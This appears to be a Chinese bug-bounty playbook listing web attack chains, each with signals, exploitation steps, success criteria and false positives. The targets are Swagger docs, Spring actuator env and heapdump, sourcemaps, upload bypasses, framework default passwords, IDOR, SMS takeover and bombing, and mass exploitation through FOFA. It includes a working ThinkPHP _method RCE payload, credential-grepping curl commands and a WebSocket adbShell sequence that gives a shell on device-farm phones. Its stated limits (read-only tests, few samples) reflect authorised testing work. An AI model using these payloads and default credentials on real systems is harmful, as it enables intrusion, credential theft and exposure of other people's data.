# 攻击链 01 · 通用 Web 与接管（链 1-14、27、28、30-34、107）

> 抽卡规则与链深判据见 `README.md` / `rules/evidence-gates.md`。本篇每条四段：信号 / 打法 / 算成 / 假点。
> 占位符：`TARGET` `HOST` `OID`（他人对象 id）`TOKEN`（会话）`ATTACKER`（自有域/监听）。

---

## 链 1 · Swagger → 批量未授权

**信号**：`/swagger-ui.html`、`/vw/api-docs`、`/v3/api-docs`、`/swagger-resources` 返回 200。
**打法**：
1. 拉 `/v2/api-docs` 或 `/v3/api-docs`，解析 `paths` 拿全量路径 + 方法 + 参数；
2. 按关键词筛高价值：`idcard|password|phone|mobile|secret|key|token|export|list|detail`；
3. 逐条 **不带任何认证头** 打（`credentials: omit`），记录返回业务 JSON 的；
4. 微服务架构对每个前缀再打一遍：`/api/v2/api-docs`、`/auth/v2/api-docs`、`/system/v2/api-docs`。
**算成**：无认证返回**他人**数据/名单/附件（带条数与实值），或能调写接口。
**假点**：只拿到文档结构不算；只回空数组/`total:0` 不算（但记差分面）；返回 `请登录` 整段 N/A。
**关键包**：`curl -sk "https://TARGET/v2/api-docs" | jq '.paths|keys'`

---

## 链 2 · actuator/env → 凭据 → RCE

**信号**：`/actuator`、`/actuator/env`、`/manage/env`、`/management/env` 200（含 `/{微服务前缀}/actuator`）。
**打法**：
1. `/actuator/env` 搜 `password|secret|jdbc|redis|mysql|datasource|aliyun|accessKey`；
2. 值被打码 `******` → 转 `/actuator/heapdump`（链 3）或 `/actuator/jolokia` 反射取 Environment；
3. `/actuator/configprops` 常有未打码的完整配置；
4. 拿到 DB/Redis 凭据 → 直连验活（只读一条）→ 再判能否 UDF/写文件。
**算成**：凭据可用（真连上并读出库名/一条数据）= 有链；能执行 = 高危以上。
**假点**：只 `/actuator/health` 200 不算；`******` 打码且无 heapdump 拿不到明文 = 加固（与 MiSRC 口径一致：actuator 无影响路径不报）。
**关键包**：`curl -sk "https://TARGET/actuator/env" | grep -iE 'password|secret|jdbc'`

---

## 链 3 · actuator/heapdump → 内存凭据

**信号**：`/actuator/heapdump` 可下载（几十到几百 MB）。
**打法**：
1. 下载（匿名不行就带任一低权 token）；
2. `strings heap.hprof | grep -iE 'password|jdbc:|redis|secret|accessKey' | head`；
3. 优先找连接串（`jdbc:mysql://user:pass@host`）与 JWT 密钥；
4. 顺带查内存里的 PII（手机号/身份证正则）—— 但按 `src-value` §2.5，普通 PII 不单收。
**算成**：提出**可用**凭据并验活；或提出 JWT 密钥能伪造管理员票。
**假点**：只有类名/包名/框架版本；提出来的密码连不上（已改）；只有明文手机号（不单收）。

---

## 链 4 · SourceMap → 硬编码钥/签名盐 → 伪造请求

**信号**：JS 末尾 `//# sourceMappingURL=`，或直接 `x.js.map` 200 且 `Content-Type: application/json`。
**打法**：
1. 下 map，取 `sourcesContent` 还原源码（`jq -r '.sourcesContent[]'`）；
2. grep `apiKey|secretKey|accessKey|appSecret|password|token|salt|sign|AES|RSA`；
3. 找签名函数：`md5(...)`/`hmac`/`sort(params)`，还原拼接顺序（**关键是拼接规则，不只是 key**）；
4. 用钥/盐自己算签名，打"只要 sign 不要 Cookie"的口（检索/名单/写接口）。
**算成**：签名过、业务接口真返回数据（不是只过网关还 401）；或钥能直连服务。
**假点**：map 是 SPA fallback（返回 text/html 且大小=首页）；钥是占位/过期；只过网关签名、业务仍要会话 = 半条。

---

## 链 5 · 任意上传 → 执行/覆盖/读他人

**信号**：头像、附件、导入、编辑器内上传、富文本图片。
**打法**（七面全测，不止 RCE）：
1. 传 `UPLOAD_OK` marker，改后缀（大小写/双写/冷门后缀/尾点/`;`/`%00`/`::$DATA`）+ CT/magic 解耦；
2. 按栈试解析链：IIS `a.asp;.jpg` / `a.jpg/.php`；Apache `a.php.jpg` + `.htaccess`；Nginx `cgi.fix_pathinfo`；Tomcat `.war`；
3. 存储授权面：路径可预测（`/upload/{userId}/`）、文件 id 可换 → 读/覆盖他人文件；
4. 处理链：缩略图 → ImageMagick/FFmpeg；文档预览 → XXE/SSRF；解压 → zip slip。
**算成**：访问 marker 返回 `UPLOAD_OK`（可解析）；或覆盖他人对象成功；或处理器触发 SSRF/XXE/命令。
**假点**：只 200 能下载但处理器不解析；只是自己前缀；CDN 纯静态（又拍/OSS/S3 无执行）；白名单严格且双扩展名不执行。

---

## 链 6 · 管理后台 → 默认口令

**信号**：`/admin`、`/manage`、`/console`、`/system` 返回登录页；框架指纹明确（若依/JeecgBoot/yudao/Spring Boot Admin）。
**打法**：
1. **先查该框架官方默认密码**（优先级高于通用字典）：若依 `admin/admin123`、JeecgBoot `admin/123456`、yudao-cloud `admin/Admin@123`、XXL-JOB `admin/123456`、Druid `admin/admin`、Nacos `nacos/nacos`、Harbor `admin/Harbor12345`；
2. **大小写与年份变体必试**：`Admin@123`/`ADMIN@123`/`admin@123`/`Admin@2024~2026`（yudao 曾因只试小写漏掉大写而误判"默认口已改"）；
3. 登录端点若吃空验证码（`captchaVerification=""`、`uuid=""`）→ 直接省掉 OCR；
4. 进后台后按"平台管理员"面打：数据源配置/日志/租户/文件配置/定时任务。
**算成**：真进后台 + 能读敏感配置或能改（改能改回去的）。
**假点**：只到登录页 200；默认口已改且锁定；进的是空租户没有数据；只改了自己的展示名。

---

## 链 7 · 若依 → 手机注册绕过

**信号**：`/prod-api/` 前缀、`captchaImage` 接口、若依默认前端。
**打法**：
1. `/prod-api/register` 常已关 → 试 `/prod-api/user/mobile/register`（历史遗留常仍开）；
2. body 带 `userName/password/phone/code:"1234"`，验证码常服务端不校验；
3. 注册成功拿 token → 打后台功能面（用户/角色/部门 list）。
**算成**：注册成功 + 拿到会话 + 能读他人数据（普通注册本身不是洞）。
**假点**：注册的是前台 user 且 `/api` 下无业务 controller；验证码真校验；注册即锁定。

---

## 链 9 · IDOR 生产者-消费者

**信号**：`list/search/page/export` 返回他人 id（`userId`/`orderId`/`fileId`）；详情接口吃 id。
**打法**：
1. 列表抄 id（含附件、导出、审批流、日志里的 id）；
2. 用该 id 打 `detail/update/delete/download`，先只读；
3. 写只对**自建对象**做；他人对象只到"返回他人数据"为止；
4. 无第二账号也能闭环：自己用匿名写口写进 A，再从 B 视角读（跨主体实证）。
**算成**：读到他人未公开数据（按 `src-value` §2.6，ID 还要可批量或可枚举）；或写到他人对象。
**假点**：换 id 回显还是自己数据（参数被忽略）；只回空壳；单条随机 UUID 且拿不到第二条。

---

## 链 10 · 去掩码接口

**信号**：JS 含 `getNoMaskData`/`getRaw*`/`getFull*`/`noMask`/`showPlain`。
**打法**：
1. 先打正常列表（掩码 `138****1234`），再打去掩码版：`?standardKey=phone`/`?field=mobile`；
2. 同一个对象 id 两版对比，证明掩码只是前端。
**算成**：去掩码接口返回完整手机/身份证且**是他人**的。
**假点**：只对自己账号去掩码；接口要管理员权限；返回的仍是掩码。

---

## 链 11 · WebSocket / SockJS / DDP 绕 WAF

**信号**：JS 含 `SockJS`/`socket.io`/`DDP`/`Meteor`；`/sockjs/info` 可访问。
**打法**：
1. 探 `/sockjs/info` 拿 `server_id`，连 `wss://TARGET/sockjs/{id}/{session}/websocket`；
2. 枚举 RPC 方法（`{"msg":"method","method":"..."}`），看能否无认证调用；
3. Origin 三态测：`ATTACKER` / `null` / 不带 Origin；
4. 消息体带 `userId/roomId` → 换他人 id（链见 `websocket-test.md` §4.3）。
**算成**：无 token 或跨 Origin 读到/写到他人数据。
**假点**：只 101 握手；只公开频道；服务端按会话重写身份。

---

## 链 12 · REST 资源端点全方法 → BFLA

**信号**：接口名是名词复数（`/place`/`/types`/`/config`/`/role`）；响应头 `Allow: GET,POST,HEAD,OPTIONS`；DRF 响应含 `count/results`；前端只调 GET。
**打法**（前端只调 GET ≠ 后端只注册 GET）：
1. GET 列表确认资源与 id 格式；
2. POST 建**自己的**资源拿 id（应 201）；
3. PATCH/PUT/DELETE 自己的 id 验方法开放（200/204）；
4. 负面对照：无 token 同请求应 401/403（证明"鉴权做了、授权没做"= BFLA）；
5. 不 PATCH/DELETE 他人资源，用"方法开放 + 无归属校验 + 自建 id 链式证明"定级。
**算成**：POST 201 + 无 token 401；或写方法对普通用户开放。
**假点**：写方法 403；只能写自己；只会 200 但没有落库。

---

## 链 13 · 业务参数塞值 + 数值 id 扫段

**信号**：登录后接口入参含 `expertUserId`/`auditorId`/`assigneeId`/`ownerId`；功能是"切换/指派/转交"；id 是自增数字。
**打法**（**别套 IDOR 模板**：IDOR 测"读不该读的"，本链测"塞不该塞的"+"扫段枚举"）：
1. 读路径先死透（确认 IDOR 被 WHERE 挡），记下但不停在这；
2. **塞值**：把 id 换成"不属于本上下文的合法 id"（别区专家/别部门审核人），看后端是拒绝 / 接受无副作用 / 接受且有副作用；
3. **扫段**（只读限速）：id 从 1 递增，看是否返回该实体完整字段；每接口 ≤5 条样本证明可枚举即可；
4. 负面对照：无登录同请求应被拒。
**算成**：塞值后流程状态真变（业务流程破坏）；或扫段出他人完整实体（链式 PII）。
**假点**：塞值被归属/领域校验拒；扫段只回自己；只回存在性差异（不算）。

---

## 链 14 · 逐接口鉴权漏配（filter exclude）

**信号**：同前缀兄弟接口响应码不一致（有的 401 有的 200）；后端用 `excludePathPatterns`/`permitAll`/白名单；存在非 HTTP 入口（MQTT/WS/DB/AJP/RPC）。
**打法**：
1. 对每个同前缀路径发 GET（带/不带 token 各一次），记码：401/403/业务拒绝码=被拦；200/业务成功码=**可能漏配**；
2. nginx 前 200 空响应的带 `Origin`/`Referer` 重发，看是否穿透到后端；
3. `5000 method not supported` = 路径有 handler 且在 filter 前；返业务码 = 穿到 handler；
4. 协议层单独测：`mosquitto_sub -h HOST -p 1883 -t '#' -v`、`redis-cli -h HOST INFO`、AJP ghostcat、WS 直连枚举。
**算成**：无 token 返回业务数据/预签名 URL；或协议层匿名连接成功并能读。
**假点**：从 N 个 401 外推"全站鉴权扎实"；`5000` 当绕过；只 200 空 body。

---

## 链 27 · 返回包篡改

**信号**：验证码/登录/权限接口返回 `success`/`code`/`role`/`isAdmin`/`status`。
**打法**：六类各试一次 —— 验证码改 `success:true`；身份改 `role:admin`；登录改 `loginResult:success`；业务改 `status:approved`；次数改 `remaining:999`；归属改 `userId`。
**算成**：**后续接口不再独立校验**，改包真能过（有会话/能写）。
**假点**：只前端放行；后端二次校验；改完还是 403。**"只改响应能看页面"不算洞。**

---

## 链 28 · ThinkPHP _method RCE

**信号**：ThinkPHP 指纹（`X-Powered-By: ThinkPHP`、`/index.php/index/index`、报错含 `think\`）。
**打法**：
1. 优先直传：`POST /index.php/index/index/index` body `_method=__construct&filter[]=system&method=get&get[]=id`；
2. 换路径：`/api/home_api/ticket`、`/api/index/index/index`、实际控制器名；
3. filter 换 `system|passthru|exec|shell_exec`，method 换 `get|post|cookie|request`；
4. 5.0.x 还可试 `invokefunction`/`call_user_func_array`（PHP8 新站常已修）。
**算成**：命令回显。
**假点**：关键字被 WAF 403；captcha 路由已变；返回 404 路由层已改。

---

## 链 30 · SMS 短信接管

**信号**：`sms/list`、`sendSms`、`getMsgCode`、回包里带短信记录。
**打法**：
1. 查短信记录接口是否可读他人验证码（`/sms/list?phone=`）；
2. 拿到码 → 重置密码/绑定手机 → 接管；
3. 退一步：发码接口无频控 + 图形码可 OCR（`ddddocr`）→ 短信轰炸（按平台阈值判定，如美团 30 条/分钟、MiSRC 5 分钟 50 条）。
**算成**：读到他人码并完成接管；或达平台轰炸阈值。
**假点**：只发一条成功；码 5 分钟过期且绑定会话；只回 `发送成功` 但没有到账（假成功）。

---

## 链 31 · 开发绕过参数

**信号**：JS 含 `nochecksession`/`nosession`/`bypass`/`debug`/`skipAuth`/`test=1`。
**打法**：把这些参数/头逐个加到高权接口上：`?nochecksession=1`、`?debug=true`、`?bypass=1`、`X-Debug: 1`。
**算成**：加了参数后原本 401 的接口返回数据。
**假点**：参数被忽略（响应一致）；只前端读这个参数；加了仍 401。

---

## 链 32 · 微服务前缀推导

**信号**：已知 `/api/{prefix}/` 前缀。
**打法**：按网关常见前缀穷举（低频）：`uap→global/common/mssp/base/core/auth`；`auth→system/file/job/sql/gateway/monitor`；`system→monitor/tool/gen/job/config`；`api→admin/manage/system/config/common`；同时打 `/{prefix}/actuator/env`、`/{prefix}/v2/api-docs`、`/{prefix}/eureka/apps`。
**算成**：新前缀下出未授权数据或配置。
**假点**：全 404；全返同一网关错误码（同闸，见 `dig-scope` §4.1.2）。

---

## 链 33 · 学号/ID 规律遍历

**信号**：id 是 `年份+序号`（`2024001`）；有 `getByIds`/`batch` 接口。
**打法**：先二分确定范围（`ids:[2024001,2024500]` 看返回条数），再小样本验证（≤5 条），**不批量拖库**。
**算成**：返回他人记录（按 §2.6 要求可枚举，此形态天然满足）。
**假点**：只回自己；id 有校验位/随机后缀；批量口有归属过滤。

---

## 链 34 · 校园/企业通杀

**信号**：确认某校/某企业一个洞 + 能识别厂商产品名。
**打法**：
1. 提取产品指纹（标题/静态路径/Cookie 名/JS 特征）；
2. FOFA 搜同指纹（`body="xxx"` / `icon_hash` / `cert`）；
3. 同一条链逐站复现，**每站独立取证**（域名+回包+数据），每站独立提交；
4. 通用型可再提 CNVD（影响站点 >10）。
**算成**：多站同链成立，证据各自独立。
**假点**：只 FOFA 出资产没实测；把一家洞写到另一家域名上；同一站重复提交。

---

## 链 107 · 设备农场（openstf/魔改 STF）越权借机 → 真机命令执行

**信号**：`testit`/`rentdev`/`device farm`/云真机子域；AngularJS `ng-app` + Express + openresty + `/static/app/build/<id>.<hash>.chunk.js`；标准 STF REST 全 404（= 魔改）；socket.io 裸连回 `Transport unknown`；前端 JS 出现 `secretSerial`/`sendByDevSocket`/`adbShell.command`。
**打法**：
1. **业务 REST 越权借机**：找借出接口（如 `/s/lend/lend`，form + `Csrftoken: <JWT>`）→ 302 Location 里拿 token（=`secretSerial`）→ `/s/user/right` 看权限位（`suitablePersonnel` 类字段=服务端把普通账号判为适格）；
2. 持 token 进控制台域：`GET /app/devices/secret/<token>` → 设备全指纹（IMEI/未发布型号/内部构建号/公网 IP/流媒体端点）；
3. 事件流侦察：`wss://HOST/socket.io/?<自定义参数>=<token>&EIO=3&transport=websocket`（帧 `42["event",data]`）→ 设备池 serial/channel/owner 可枚举；
4. 找真实指令通道：前端 `DevSocket` 工厂揭示 `oriUrl + deviceUrl + "?secretSerial=" + secretSerial`，是**纯 JSON WebSocket（非 socket.io）**；
5. 协议三连（缺一不动）：连 `wss://HOST/d/<app>/<serial>/<port>/?secretSerial=<token>` → 首帧 `{action:"group.invite",data:""}` → `{action:"adbShell.init",data:{data:""}}`（收到 `adbShell.Propt`）→ `{action:"adbShell.command",data:{data:"id\n"}}`（**必须带 `\n`**，否则只有打字回显不执行）；
6. 收尾立刻归还设备（最小伤害）；token 归还即失效（可作绑定真实性反证）。
**算成**（三件套缺一不可）：shell 提示符带设备代号 + `uid=… context=u:r:shell:s0` + `getprop` 型号与目标机型一致。
**假点**：只看到命令回显（缺终结符 = 未执行）；沙箱 `uid=`（不是真机）；只进控制台没指令通道；TLS 指纹风控导致脚本全 401（改用真实浏览器 Console）。
**定性**：Web 越权（BFLA/逻辑缺陷）+ 未发布硬件信息泄露，**不写"安卓系统漏洞"**（shell 是平台调试权限 uid=2000）。
